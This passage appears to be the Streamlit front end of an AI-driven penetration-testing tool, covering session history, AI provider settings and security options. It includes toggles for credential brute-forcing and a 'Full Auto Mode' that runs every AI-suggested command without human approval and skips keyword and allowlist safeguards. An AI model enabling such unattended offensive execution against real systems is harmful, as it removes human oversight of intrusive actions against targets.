    st.markdown("<h1 class='main-header'>🕐 Session History</h1>", unsafe_allow_html=True)

    if not check_backend_health():
        st.error("Backend is not available. Please start the FastAPI server.")
        return

    history = get_session_history()

    if not history:
        st.info("No sessions recorded yet. Start a new session to build history.")
        return

    # Summary metrics row
    active = sum(1 for s in history if s.get("active_in_memory"))
    completed = sum(1 for s in history if s.get("status") == "completed")
    failed = sum(1 for s in history if s.get("status") == "failed")
    total_vulns = sum(s.get("vuln_count", 0) for s in history)

    c1, c2, c3, c4 = st.columns(4)
    c1.metric("Total Sessions", len(history))
    c2.metric("Active", active)
    c3.metric("Completed", completed)
    c4.metric("Total Vulns Found", total_vulns)

    st.markdown("---")

    # ── Bulk history actions ──────────────────────────────────────────────────
    act1, act2, _act3 = st.columns([1.2, 1.2, 2.6])
    with act1:
        if st.session_state.get("confirm_clear_all_history"):
            st.warning("Delete **all** session history? This cannot be undone.")
            cc1, cc2 = st.columns(2)
            with cc1:
                if st.button("⚠️ Confirm", type="primary", key="confirm_clear_all_btn",
                             use_container_width=True):
                    r = api_session.delete(f"{API_BASE}/sessions")
                    st.session_state.confirm_clear_all_history = False
                    st.session_state.selected_session = None
                    if r.status_code == 200:
                        st.success("All history cleared.")
                    else:
                        st.error("Failed to clear history.")
                    time.sleep(0.5)
                    st.rerun()
            with cc2:
                if st.button("Cancel", key="cancel_clear_all_btn", use_container_width=True):
                    st.session_state.confirm_clear_all_history = False
                    st.rerun()
        else:
            if st.button("🗑️ Clear ALL History", key="clear_all_hist_btn",
                         use_container_width=True):
                st.session_state.confirm_clear_all_history = True
                st.rerun()
    with act2:
        failed_ids = [s["session_id"] for s in history if s.get("status") == "failed"]
        if failed_ids:
            if st.button(f"🧹 Clear Failed ({len(failed_ids)})", key="clear_failed_btn",
                         use_container_width=True):
                _ok = 0
                for fid in failed_ids:
                    try:
                        if api_session.delete(f"{API_BASE}/sessions/{fid}").status_code == 200:
                            _ok += 1
                    except Exception:
                        pass
                st.success(f"Cleared {_ok} failed session(s).")
                time.sleep(0.5)
                st.rerun()

    st.markdown("---")

    # Status filter
    status_filter = st.selectbox(
        "Filter by status",
        ["All", "active", "initialized", "scanning", "analyzing", "executing", "ready", "completed", "failed"],
        key="history_status_filter"
    )

    filtered = history if status_filter == "All" else [
        s for s in history
        if (status_filter == "active" and s.get("active_in_memory"))
        or (status_filter != "active" and s.get("status") == status_filter)
    ]

    st.caption(f"Showing {len(filtered)} of {len(history)} session(s)")

    _STATUS_COLORS = {
        "initialized": "#2d3748", "scanning": "#975a16", "analyzing": "#22543d",
        "executing": "#702459", "ready": "#4caf50", "completed": "#388e3c", "failed": "#d32f2f"
    }

    for s in filtered:
        status = s.get("status", "unknown")
        color = _STATUS_COLORS.get(status, "#555")
        in_mem = " 🟢 active" if s.get("active_in_memory") else ""
        target = s.get("target_ip", "?")
        domain = f" / {s['target_domain']}" if s.get("target_domain") else ""
        created = (s.get("created_at") or "")[:19].replace("T", " ")

        with st.expander(
            f"🎯 {target}{domain}  |  status: {status}{in_mem}  |  {created}"
        ):
            col_l, col_r = st.columns([3, 1])
            with col_l:
                st.markdown(f"""
                <div class='session-card' style='border-left-color: {color}'>
                    <strong>Session ID:</strong> <code>{s['session_id']}</code><br>
                    <strong>Target:</strong> {target}{domain}<br>
                    <strong>Status:</strong> <span style='color:{color};font-weight:bold'>{status.upper()}</span><br>
                    <strong>Stage:</strong> {s.get('current_stage', 'N/A')}<br>
                    <strong>Created:</strong> {created}<br>
                    <strong>Scans:</strong> {s.get('scan_count', 0)} &nbsp;
                    <strong>Commands:</strong> {s.get('command_count', 0)} &nbsp;
                    <strong>Vulnerabilities:</strong> {s.get('vuln_count', 0)}<br>
                    <strong>Auto-approve:</strong> {'Yes' if s.get('auto_approve') else 'No'} &nbsp;
                    <strong>Fully Autonomous:</strong> {'⚡ Yes' if s.get('full_auto') else 'No'} &nbsp;
                    <strong>Auth confirmed:</strong> {'Yes' if s.get('authorization_confirmed') else 'No'}
                </div>
                """, unsafe_allow_html=True)

            with col_r:
                sid = s['session_id']
                if s.get("active_in_memory"):
                    if st.button("📂 Open", key=f"open_{sid}"):
                        st.session_state.selected_session = sid
                        st.session_state.force_nav_to_active = True
                        st.rerun()

                    if status not in ("scanning", "analyzing", "executing"):
                        if st.button("▶️ Resume", key=f"resume_{sid}",
                                     help="Continue AI analysis from current data"):
                            api_session.post(f"{API_BASE}/sessions/{sid}/resume")
                            st.success("Resumed.")
                            time.sleep(0.5)
                            st.rerun()

                        if st.button("🔄 Restart", key=f"restart_{sid}",
                                     help="Re-run nmap scan from scratch"):
                            api_session.post(f"{API_BASE}/sessions/{sid}/restart")
                            st.success("Restarting...")
                            time.sleep(0.5)
                            st.rerun()

                    if status not in ("completed", "failed"):
                        if st.button("✅ Mark Complete", key=f"complete_{sid}"):
                            result = complete_session(sid)
                            if result.get("status") == "success":
                                st.success("Session marked as completed.")
                            else:
                                st.error(result.get("message", "Failed to complete session."))
                            st.rerun()

                # Delete — available for EVERY session (failed/completed included).
                if st.session_state.get(f"confirm_del_{sid}"):
                    st.caption("Delete this session permanently?")
                    dc1, dc2 = st.columns(2)
                    with dc1:
                        if st.button("⚠️ Yes", key=f"confirm_del_btn_{sid}",
                                     type="primary", use_container_width=True):
                            r = api_session.delete(f"{API_BASE}/sessions/{sid}")
                            st.session_state[f"confirm_del_{sid}"] = False
                            if st.session_state.get("selected_session") == sid:
                                st.session_state.selected_session = None
                            if r.status_code == 200:
                                st.success("Deleted.")
                            else:
                                st.error("Delete failed.")
                            time.sleep(0.4)
                            st.rerun()
                    with dc2:
                        if st.button("Cancel", key=f"cancel_del_btn_{sid}",
                                     use_container_width=True):
                            st.session_state[f"confirm_del_{sid}"] = False
                            st.rerun()
                else:
                    if st.button("🗑️ Delete", key=f"del_hist_{sid}",
                                 help="Permanently delete this session and all its data",
                                 use_container_width=True):
                        st.session_state[f"confirm_del_{sid}"] = True
                        st.rerun()


def _doc_card(title: str, body: str, accent: str = "#4f8ef7"):
    """Render a styled documentation card with a colored left accent."""
    st.markdown(f"""
<div style="background:#1e2530;border-left:4px solid {accent};
            padding:16px 20px;border-radius:6px;margin:10px 0;">
  <div style="color:#e8eaf6;font-weight:600;font-size:1.05rem;margin-bottom:6px;">{title}</div>
  <div style="color:#b0bec5;line-height:1.7;">{body}</div>
</div>""", unsafe_allow_html=True)


def show_docs():
    """Documentation — links to standalone docs server (port 3500) in a new tab."""
    import os
    _docs_port = int(os.environ.get("DOCS_PORT", 3500))
    try:
        _host_hdr = st.context.headers.get("host", "localhost")
        _hostname = _host_hdr.split(":")[0]
    except Exception:
        _hostname = "localhost"
    _docs_url = f"http://{_hostname}:{_docs_port}"
    st.markdown(f"""
<div style="text-align:center;padding:80px 20px">
    <div style="font-size:4rem;margin-bottom:16px">&#128218;</div>
    <h2 style="color:#90caf9;margin-bottom:8px;font-family:sans-serif">KMN-CyberSeek Documentation</h2>
    <p style="color:#b0bec5;margin-bottom:28px;font-family:sans-serif">
        Documentation runs on its own server to avoid connection issues.
    </p>
    <a href="{_docs_url}" target="_blank" rel="noopener"
       style="display:inline-block;background:#4f8ef7;color:#fff;
              padding:14px 36px;border-radius:8px;text-decoration:none;
              font-size:1.1rem;font-weight:600;font-family:sans-serif">
        Open Documentation &#8599;
    </a>
    <p style="color:#455a64;margin-top:20px;font-size:.85rem;font-family:monospace">{_docs_url}</p>
</div>""", unsafe_allow_html=True)

    # placeholder to keep — start.sh must be running: python3 docs_server.py

def show_settings():
    """Settings page."""
    st.markdown("<h1 class='main-header'>⚙️ Settings</h1>", unsafe_allow_html=True)
    
    # Configuration tabs
    tab1, tab2, tab3, tab4 = st.tabs(["General", "AI Configuration", "Security", "Advanced"])
    
    with tab1:
        # ── Engine features — toggle live, persisted to .env (no manual editing) ──
        st.markdown("### 🚀 Engine Features")
        _flags = get_feature_flags_api()
        fc1, fc2, fc3 = st.columns(3)
        with fc1:
            _cov = st.toggle("🧭 Coverage Engine", value=_flags.get("coverage_engine", True),
                             help="Methodology-driven per-service playbooks + coverage progress")
        with fc2:
            _bf = st.toggle("🔓 Brute-force worker", value=_flags.get("bruteforce_enabled", False),
                            help="Background credential brute-force on auth services")
        with fc3:
            _fa = st.toggle("⚡ Full-Auto mode", value=_flags.get("full_auto_mode", False),
                            help="Execute all commands without approval — isolated labs only")
        if st.button("💾 Save Engine Features", type="primary", key="save_features"):
            res = set_feature_flags_api(coverage_engine=_cov, bruteforce_enabled=_bf, full_auto_mode=_fa)
            if res.get("status") == "success":
                st.success("Saved — applies immediately and persists across restarts.")
            else:
                st.error(res.get("message", "Failed to save features."))
        st.caption("Changes take effect immediately for new decisions; no restart needed.")
        st.markdown("---")

        st.markdown("### 🌐 General Settings")

        col1, col2 = st.columns(2)

        with col1:
            auto_refresh = st.checkbox("Enable auto-refresh", value=True)
            refresh_interval = st.slider("Refresh interval (seconds)", 1, 60, 5, disabled=not auto_refresh)
            
            theme = st.selectbox("Theme", ["Light", "Dark", "System"])
            
            results_per_page = st.number_input("Results per page", 10, 100, 25)
        
        with col2:
            notification_sound = st.checkbox("Enable notification sounds", value=True)
            show_timestamps = st.checkbox("Show timestamps in logs", value=True)
            compact_view = st.checkbox("Compact view mode", value=False)
        
        if st.button("💾 Save General Settings", type="primary"):
            # General settings are frontend-only (display preferences).
            # Persist to session_state so they survive reruns within this browser session.
            st.session_state["pref_auto_refresh"] = auto_refresh
            st.session_state["pref_refresh_interval"] = int(refresh_interval)
            st.session_state["pref_results_per_page"] = int(results_per_page)
            st.session_state["pref_show_timestamps"] = show_timestamps
            st.session_state["pref_compact_view"] = compact_view
            st.success("Display preferences saved for this session.")
    
    with tab2:
        st.markdown("### 🤖 AI Configuration")
        st.caption(
            "These settings write directly to .env on the backend (created automatically if it "
            "doesn't exist yet) - no manual file editing needed."
        )

        # Read current settings from .env (works fine if the file is empty/missing - all fields
        # just fall back to defaults below)
        env_path = os.path.join(os.getcwd(), '.env')
        env_vars = dotenv_values(env_path) if os.path.exists(env_path) else {}

        current_provider = env_vars.get("AI_PROVIDER", "local")
        provider_labels = {
            "local": "Local (Ollama)", "deepseek": "DeepSeek API", "api": "DeepSeek API",
            "openai": "OpenAI / ChatGPT API", "anthropic": "Anthropic Claude API",
            "openrouter": "OpenRouter API",
        }
        provider_env = {
            "DeepSeek API": ("DEEPSEEK_API_KEY", "DEEPSEEK_MODEL", "deepseek-chat"),
            "OpenAI / ChatGPT API": ("OPENAI_API_KEY", "OPENAI_MODEL", "gpt-4o-mini"),
            "Anthropic Claude API": ("ANTHROPIC_API_KEY", "ANTHROPIC_MODEL", "claude-3-5-sonnet-latest"),
            "OpenRouter API": ("OPENROUTER_API_KEY", "OPENROUTER_MODEL", "openai/gpt-4o-mini"),
        }
        current_ollama_url = env_vars.get("OLLAMA_URL", "http://localhost:11434")
        current_ollama_model = env_vars.get("OLLAMA_MODEL", "qwen2.5:14b")
        current_label = provider_labels.get(current_provider, "Local (Ollama)")

        ai_provider = st.selectbox(
            "AI Provider",
            ["Local (Ollama)", "DeepSeek API", "OpenAI / ChatGPT API", "Anthropic Claude API", "OpenRouter API"],
            index=["Local (Ollama)", "DeepSeek API", "OpenAI / ChatGPT API", "Anthropic Claude API", "OpenRouter API"].index(current_label),
            help="Choose a local Ollama model or a compatible cloud provider. Cloud providers send prompt data to that provider."
        )

        if ai_provider == "Local (Ollama)":
            api_key = ""  # not used for local provider
            ollama_url = st.text_input("Ollama URL", value=current_ollama_url)

            # ── Live model picker ─────────────────────────────────────────────
            st.markdown("#### 🔍 Available Models")

            col_btn, col_status = st.columns([1, 3])
            with col_btn:
                fetch_models = st.button("📋 Load Models", use_container_width=True)
            with col_status:
                st.caption("Queries the Ollama server for installed models")

            if fetch_models or st.session_state.get("_ollama_models"):
                if fetch_models:
                    try:
                        resp = api_session.get(f"{API_BASE}/ollama/models", timeout=10)
                        if resp.status_code == 200:
                            data = resp.json()
                            models_raw = data.get("models", [])
                            if models_raw:
                                st.session_state["_ollama_models"] = models_raw
                                st.session_state["_ollama_models_error"] = None
                            else:
                                err = data.get("error", "No models found — is Ollama running?")
                                st.session_state["_ollama_models_error"] = err
                        else:
                            st.session_state["_ollama_models_error"] = f"Backend error {resp.status_code}"
                    except Exception as e:
                        st.session_state["_ollama_models_error"] = str(e)

                err_msg = st.session_state.get("_ollama_models_error")
                if err_msg:
                    st.warning(f"Could not reach Ollama: {err_msg}")

                models_list = st.session_state.get("_ollama_models", [])
                if models_list:
                    # Build display labels: "deepseek-r1:8b (4.7 GB)"
                    def _model_label(m):
                        name = m.get("name", "")
                        gb = m.get("size_gb")
                        return f"{name} ({gb} GB)" if gb else name

                    model_labels = [_model_label(m) for m in models_list]
                    model_names  = [m.get("name", "") for m in models_list]

                    # Pre-select the currently configured model if it's in the list
                    default_idx = 0
                    if current_ollama_model in model_names:
                        default_idx = model_names.index(current_ollama_model)

                    selected_label = st.selectbox(
                        "Select model",
                        model_labels,
                        index=default_idx,
                        key="_ollama_model_select",
                    )
                    model_name = model_names[model_labels.index(selected_label)]

                    # Auto-detect context window when model changes
                    if (fetch_models
                            or st.session_state.get("_ctx_for_model") != model_name):
                        try:
                            info_resp = api_session.get(
                                f"{API_BASE}/ollama/model-info",
                                params={"model": model_name},
                                timeout=12,
                            )
                            if info_resp.status_code == 200:
                                info_data = info_resp.json()
                                st.session_state["_ctx_for_model"]  = model_name
                                st.session_state["_detected_ctx"]   = info_data.get("context_window", 8192)
                                st.session_state["_ctx_source"]     = info_data.get("source", "?")
                                st.session_state["_ctx_arch"]       = info_data.get("architecture") or ""
                        except Exception:
                            pass

                    detected_ctx  = st.session_state.get("_detected_ctx", 8192)
                    ctx_source    = st.session_state.get("_ctx_source", "default")
                    ctx_arch      = st.session_state.get("_ctx_arch", "")

                    col_ctx, col_src = st.columns([1, 2])
                    with col_ctx:
                        st.metric("Context window", f"{detected_ctx:,} tokens")
                    with col_src:
                        st.caption(
                            f"Source: **{ctx_source}**"
                            + (f"  ·  arch: `{ctx_arch}`" if ctx_arch else "")
                        )

                    # Allow manual override
                    override = st.checkbox("Override context window", value=False)
                    if override:
                        detected_ctx = st.number_input(
                            "Custom context window (tokens)",
                            min_value=512, max_value=2_000_000,
                            value=detected_ctx, step=512,
                        )
                    ollama_context_window = detected_ctx

                else:
                    # No models yet — fall back to manual entry
                    model_name = st.text_input("Model Name (manual)", value=current_ollama_model)
                    ollama_context_window = int(os.getenv("OLLAMA_CONTEXT_WINDOW", "8192"))
            else:
                # Before "Load Models" is clicked — show manual fallback
                st.caption("Click **Load Models** to pick from installed models, or type manually below.")
                model_name = st.text_input(
                    "Model Name",
                    value=current_ollama_model,
                    help="Any model installed via `ollama pull <name>`",
                )
                ollama_context_window = int(os.getenv("OLLAMA_CONTEXT_WINDOW", "8192"))

            col1, col2 = st.columns(2)
            with col1:
                temperature = st.slider("Temperature", 0.0, 2.0, 0.7, 0.1)
            with col2:
                max_tokens = st.number_input("Max Tokens", 100, 10000, 2000)

        else:  # Cloud API provider
            key_env, model_env, default_model = provider_env[ai_provider]
            api_key = st.text_input("API Key", value=env_vars.get(key_env, ""), type="password")
            cloud_models = {
                "DeepSeek API": ["deepseek-chat", "deepseek-reasoner"],
                "OpenAI / ChatGPT API": ["gpt-4o-mini", "gpt-4o", "gpt-4.1-mini", "o3-mini"],
                "Anthropic Claude API": ["claude-3-5-sonnet-latest", "claude-3-7-sonnet-latest", "claude-3-5-haiku-latest"],
                "OpenRouter API": ["openai/gpt-4o-mini", "anthropic/claude-3.5-sonnet", "google/gemini-2.0-flash-001", "deepseek/deepseek-chat"],
            }[ai_provider]
            configured_model = env_vars.get(model_env, default_model)
            model_options = cloud_models + ([configured_model] if configured_model not in cloud_models else []) + ["Custom model..."]
            model_choice = st.selectbox(
                "Model", model_options,
                index=model_options.index(configured_model) if configured_model in model_options else 0,
                key=f"cloud_model_{ai_provider}",
            )
            model_name = (
                st.text_input("Custom model identifier", value=configured_model)
                if model_choice == "Custom model..." else model_choice
            )
            ollama_url = ""              # not applicable for this provider
            ollama_context_window = None # not applicable

            st.info(f"{ai_provider} uses the model identifier entered above.")

        # AI behavior settings
        st.markdown("### 🧠 AI Behavior")
        
        col1, col2 = st.columns(2)
        
        with col1:
            risk_tolerance = st.select_slider(
                "Risk Tolerance",
                options=["Very Conservative", "Conservative", "Balanced", "Aggressive", "Very Aggressive"],
                value="Balanced"
            )
            
            max_command_complexity = st.select_slider(
                "Max Command Complexity",
                options=["Simple", "Moderate", "Complex", "Very Complex"],
                value="Complex"
            )
        
        with col2:
            auto_escalate = st.checkbox("Auto-escalate after success", value=True)
            learn_from_mistakes = st.checkbox("Learn from failed commands", value=True)
            maintain_context = st.checkbox("Maintain session context", value=True)
        
        if st.button("💾 Save AI Settings", type="primary"):
            if not check_backend_health():
                st.error(
                    "⚠️ Backend is not running. Start it first with `./start.sh`, "
                    "then retry saving settings."
                )
            else:
                with st.spinner("Saving configuration..."):
                    payload = {
                        "provider": ai_provider,
                        "api_key": api_key if ai_provider != "Local (Ollama)" else "",
                        "model_name": model_name,
                        "ollama_url": ollama_url if ai_provider == "Local (Ollama)" else "",
                        "ollama_context_window": ollama_context_window if ai_provider == "Local (Ollama)" else None,
                    }
                    try:
                        response = api_session.post(f"{API_BASE}/settings/ai", json=payload)
                        if response.status_code == 200:
                            info = response.json()
                            ctx_info = (
                                f", context: **{info['context_window']:,} tokens**"
                                if info.get("context_window") else ""
                            )
                            st.success(
                                f"AI settings saved! Now using **{info.get('provider', payload['provider'])}** "
                                f"with model **{info.get('model', model_name)}**{ctx_info}."
                            )
                            time.sleep(1)
                            st.rerun()
                        else:
                            try:
                                detail = response.json().get("detail", response.text)
                            except Exception:
                                detail = f"HTTP {response.status_code} — backend may not be running on port 8000"
                            st.error(f"Failed to save settings: {detail}")
                    except Exception as e:
                        st.error(f"Connection error: {e}")
    
    with tab3:
        st.markdown("### 🔒 Security Settings")
        
        st.markdown("#### Command Approval")
        col1, col2 = st.columns(2)
        
        with col1:
            require_approval = st.checkbox("Require approval for high-risk commands", value=True)
            approval_timeout = st.number_input("Approval timeout (minutes)", 1, 60, 15)
            
            audit_logging = st.checkbox("Enable audit logging", value=True)
            encrypt_evidence = st.checkbox("Encrypt evidence files", value=False)
        
        with col2:
            session_timeout = st.number_input("Session timeout (hours)", 1, 72, 24)
            max_parallel_commands = st.number_input("Max parallel commands", 1, 10, 3)
            
            auto_cleanup = st.checkbox("Auto-cleanup old sessions", value=True)
            cleanup_days = st.number_input("Cleanup after (days)", 1, 365, 30)
        
        st.markdown("#### API Authentication")
        st.caption(
            "The backend API requires this key on every request (auto-generated on first run, "
            "stored in .env as API_AUTH_TOKEN). You'll need it if you call the API directly (e.g. curl)."
        )
        current_token = _load_api_token()
        if current_token:
            st.text_input("Current API Key", value=current_token, type="password", disabled=True)
        else:
            st.warning("No API_AUTH_TOKEN found yet - start the backend once to generate it.")

        st.markdown("#### Vulnerability Intelligence (optional)")
        st.caption(
            "Adds CVE/CVSS enrichment to scan findings via the [Vulners](https://vulners.com) API, "
            "on top of Nmap's built-in vuln scripts. Leave blank to skip - findings still work "
            "without it, just without CVE matching. Get a key at vulners.com/api-keys."
        )
        env_path_vulners = os.path.join(os.getcwd(), '.env')
        env_vars_vulners = dotenv_values(env_path_vulners) if os.path.exists(env_path_vulners) else {}
        current_vulners_key = env_vars_vulners.get("VULNERS_API_KEY", "")
        vulners_key_input = st.text_input(
            "Vulners API Key", value=current_vulners_key, type="password", key="vulners_api_key_input"
        )
        if st.button("💾 Save Vulners API Key"):
            try:
                resp = api_session.post(f"{API_BASE}/settings/vulners", json={"api_key": vulners_key_input})
                if resp.status_code == 200:
                    st.success(resp.json().get("message", "Saved."))
                else:
                    st.error(f"Failed to save: {resp.text}")
            except Exception as e:
                st.error(f"Connection error: {e}")

        st.markdown("#### Access Control")
        enable_auth = st.checkbox("Enable authentication", value=False)
        
        if enable_auth:
            auth_method = st.selectbox("Authentication Method", ["Local Users", "LDAP", "OAuth"])
            
            if auth_method == "Local Users":
                st.info("Configure local users in the admin panel.")
            elif auth_method == "LDAP":
                ldap_server = st.text_input("LDAP Server")
                ldap_domain = st.text_input("LDAP Domain")
            elif auth_method == "OAuth":
                client_id = st.text_input("Client ID")
                client_secret = st.text_input("Client Secret", type="password")
        
        if st.button("💾 Save Security Settings", type="primary"):
            payload = {
                "require_approval_high_risk": require_approval,
                "approval_timeout_minutes": int(approval_timeout),
                "audit_logging": audit_logging,
                "session_timeout_hours": int(session_timeout),
                "max_parallel_commands": int(max_parallel_commands),
                "auto_cleanup": auto_cleanup,
                "cleanup_after_days": int(cleanup_days),
            }
            try:
                resp = api_session.post(f"{API_BASE}/settings/security", json=payload, timeout=10)
                if resp.status_code == 200:
                    st.success(resp.json().get("message", "Security settings saved."))
                else:
                    st.error(f"Failed to save ({resp.status_code}): {resp.text[:200]}")
            except Exception as e:
                st.error(f"Connection error: {e}")
    
    with tab4:
        st.markdown("### ⚙️ Advanced Settings")
        
        st.markdown("#### Backend Configuration")
        backend_url = st.text_input("Backend API URL", BACKEND_URL)
        api_timeout = st.number_input("API Timeout (seconds)", 1, 300, 30)
        
        st.markdown("#### Database")
        db_path = st.text_input("Database Path", "kmn_cyberseek.db")
        backup_interval = st.selectbox("Backup Interval", ["Never", "Daily", "Weekly", "Monthly"])
        
        if backup_interval != "Never":
            backup_path = st.text_input("Backup Path", "./backups")
            keep_backups = st.number_input("Keep backups (days)", 1, 365, 30)
        
        st.markdown("#### Logging")
        log_level = st.selectbox("Log Level", ["DEBUG", "INFO", "WARNING", "ERROR", "CRITICAL"])
        log_file = st.text_input("Log File", "kmn_cyberseek.log")
        log_rotation = st.checkbox("Enable log rotation", value=True)
        
        if log_rotation:
            max_log_size = st.number_input("Max log size (MB)", 1, 1000, 100)
            backup_count = st.number_input("Backup count", 1, 50, 5)
        
        st.markdown("#### Development")
        debug_mode = st.checkbox("Debug mode", value=False)
        enable_metrics = st.checkbox("Enable performance metrics", value=True)

        st.markdown("#### 🧠 Local LLM Context Window")
        st.info(
            "Set this to your Ollama model's `num_ctx` value. "
            "The system auto-selects a compact system prompt for smaller windows "
            "and scales command-output truncation so the AI never runs out of context.",
            icon="ℹ️",
        )
        ctx_options = {
            "4 096  — small/fast (llama3.2:3b, deepseek-r1:7b)": 4096,
            "8 192  — small (llama3.1:8b, deepseek-r1:8b)": 8192,
            "16 384 — mid (mistral, codellama:13b)": 16384,
            "32 768 — default (qwen2.5:14b, deepseek-r1:14b) ★": 32768,
            "65 536 — xlarge (qwen2.5:32b, deepseek-r1:32b)": 65536,
            "131 072 — huge (qwen2.5:72b, deepseek-r1:70b)": 131072,
        }
        ctx_default_label = "32 768 — default (qwen2.5:14b, deepseek-r1:14b) ★"
        selected_ctx_label = st.selectbox(
            "Model context window (tokens)",
            list(ctx_options.keys()),
            index=list(ctx_options.keys()).index(ctx_default_label),
        )
        ollama_context_window = ctx_options[selected_ctx_label]
        st.caption(
            f"Selected: **{ollama_context_window:,} tokens**. "
            "For DeepSeek API provider this setting is ignored (API has large context)."
        )

        st.markdown("#### 🤖 Autonomous Execution")
        st.warning(
            "**FULL_AUTO_MODE** — The AI will execute *every* suggested command without "
            "human approval, regardless of risk level. Use only on isolated lab networks "
            "where you have explicit written authorization to test.",
            icon="⚠️",
        )
        full_auto_mode = st.checkbox(
            "Enable Full Auto Mode",
            value=False,
            help="Bypasses keyword backstop, binary allowlist, and depth limit. "
                 "authorization_confirmed still required per session.",
        )

        if st.button("💾 Save Advanced Settings", type="primary"):
            payload = {
                "log_level": log_level,
                "log_file": log_file,
                "debug": debug_mode,
                "db_path": db_path,
                "full_auto_mode": full_auto_mode,
                "ollama_context_window": ollama_context_window,
            }
            try:
                resp = api_session.post(f"{API_BASE}/settings/advanced", json=payload, timeout=10)
                if resp.status_code == 200:
                    info = resp.json()
                    mode_label = "ON ⚠️" if info.get("full_auto_mode") else "off"
                    ctx_val = info.get("ollama_context_window", ollama_context_window)
                    st.success(
                        f"{info.get('message', 'Advanced settings saved.')} "
                        f"(log: {info.get('log_level', log_level)}, "
                        f"full_auto: {mode_label}, "
                        f"ctx: {ctx_val:,} tokens)"
                    )
                else:
                    st.error(f"Failed to save ({resp.status_code}): {resp.text[:200]}")
            except Exception as e:
                st.error(f"Connection error: {e}")
        
        st.markdown("---")
        
        # Danger zone
        st.subheader("Danger Zone")
        st.warning("These actions cannot be undone.")
        if st.button("🗑️ Clear ALL Sessions and Data", type="primary"):
            response = api_session.delete(f"{API_BASE}/sessions")
            if response.status_code == 200:
                st.session_state.selected_session = None
                st.success("All database records cleared!")
                time.sleep(1)
                st.rerun()
            else:
                st.error(f"Failed to clear all sessions: {response.status_code}")


if __name__ == "__main__":
    main()
